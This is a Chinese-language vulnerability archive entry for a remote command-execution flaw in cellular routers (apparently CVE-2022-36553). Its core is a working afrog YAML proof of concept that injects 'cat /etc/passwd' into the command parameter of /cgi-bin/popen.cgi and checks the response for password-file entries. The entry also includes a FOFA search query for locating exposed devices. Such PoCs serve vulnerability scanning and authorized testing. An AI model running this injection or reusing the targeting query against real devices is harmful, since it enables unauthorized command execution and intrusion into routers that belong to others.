---
title: 'cellular-router-rce: Cellular Router命令执行漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: cellular-router
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/cellular-router-rce.yaml
biupoc_url: https://poc.biu.life/ti/LjazKs7fLJ4iDFgslWaVfDkNF9UXRz-QjxiId_k_njZyQ_1oqYRlosvNY66L1LHZgzhQ1JMtcVeyAcZrZtNb4n2m3t-FYg
references:
- https://nvd.nist.gov/vuln/detail/CVE-2022-36553
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cves/2022/CVE-2022-36553.yaml
- https://github.com/zan8in/afrog/blob/main/v2/pocs/afrog-pocs/vulnerability/cellular-router-rce.yaml
- https://zhuanlan.zhihu.com/p/657923559
- https://stack.chaitin.com/poc/detail/3379
- https://cn-sec.com/archives/2062939.html
- https://gist.github.com/Nwqda/b27418ab801eb0b9cdbe8d042cb0249b
- https://hytec.co.jp/eng/products/our-brand/hwl-2511-ss.html
- https://s4e.io/tools/hytec-inter-hwl-2511-ss-rce-cve-2022-36553
- https://pentest-tools.com/vulnerabilities-exploits/hytec-inter-hwl-2511-ss-remote-command-execution_2143
---

# cellular-router-rce: Cellular Router命令执行漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/LjazKs7fLJ4iDFgslWaVfDkNF9UXRz-QjxiId_k_njZyQ_1oqYRlosvNY66L1LHZgzhQ1JMtcVeyAcZrZtNb4n2m3t-FYg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：cellular-router
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

移动路由器（Cellular Router）是一种利用移动网络提供无线互联网连接的设备。它们类似于传统路由器，但不同于使用有线连接（如以太网或DSL），它们利用移动数据网络来建立互联网连接。Cellular Router存在命令执行漏洞，攻击者通过在受攻击系统上执行恶意命令，从而获取未授权的系统访问权限。fofa: title="index" && header="lighttpd/1.4.30"

## PoC

```yaml
id: cellular-router-rce

info:
  name: Cellular Router命令执行漏洞
  author: fgz
  severity: critical
  verified: true
  description: |-
    移动路由器（Cellular Router）是一种利用移动网络提供无线互联网连接的设备。它们类似于传统路由器，但不同于使用有线连接（如以太网或DSL），它们利用移动数据网络来建立互联网连接。Cellular Router存在命令执行漏洞，攻击者通过在受攻击系统上执行恶意命令，从而获取未授权的系统访问权限。
    fofa: title="index" && header="lighttpd/1.4.30"
  tags: cellular-router,rce
  created: 2023/09/14

set:
  hostname: request.url.host
rules:
  r0:
    request:
      raw: |
        GET /cgi-bin/popen.cgi?command=ping%20-c%204%201.1.1.1;cat%20/etc/passwd&v=0.1303033443137912 HTTP/1.1
        Host: {{hostname}}
        Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8
        Accept-Language: zh-CN,zh;q=0.8,zh-TW;q=0.7,zh-HK;q=0.5,en-US;q=0.3,en;q=0.2
        Accept-Encoding: gzip, deflate
        Upgrade-Insecure-Requests: 1
        Sec-Fetch-Dest: document
        Sec-Fetch-Mode: navigate
        Sec-Fetch-Site: none
        Sec-Fetch-User: ?1
        Te: trailers
        Connection: close
    expression: response.status == 200 && "root:.*?:[0-9]*:[0-9]*:".bmatches(response.body)
expression: r0()
```

独立文件：[`pocs/2025/2025_cellular-router-rce-cellular-router命令执行漏洞.yaml`](../../pocs/2025/2025_cellular-router-rce-cellular-router命令执行漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/cellular-router-rce.yaml
- https://nvd.nist.gov/vuln/detail/CVE-2022-36553
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cves/2022/CVE-2022-36553.yaml
- https://github.com/zan8in/afrog/blob/main/v2/pocs/afrog-pocs/vulnerability/cellular-router-rce.yaml
- https://zhuanlan.zhihu.com/p/657923559
- https://stack.chaitin.com/poc/detail/3379
- https://cn-sec.com/archives/2062939.html
- https://gist.github.com/Nwqda/b27418ab801eb0b9cdbe8d042cb0249b
- https://hytec.co.jp/eng/products/our-brand/hwl-2511-ss.html
- https://s4e.io/tools/hytec-inter-hwl-2511-ss-rce-cve-2022-36553
- https://pentest-tools.com/vulnerabilities-exploits/hytec-inter-hwl-2511-ss-remote-command-execution_2143
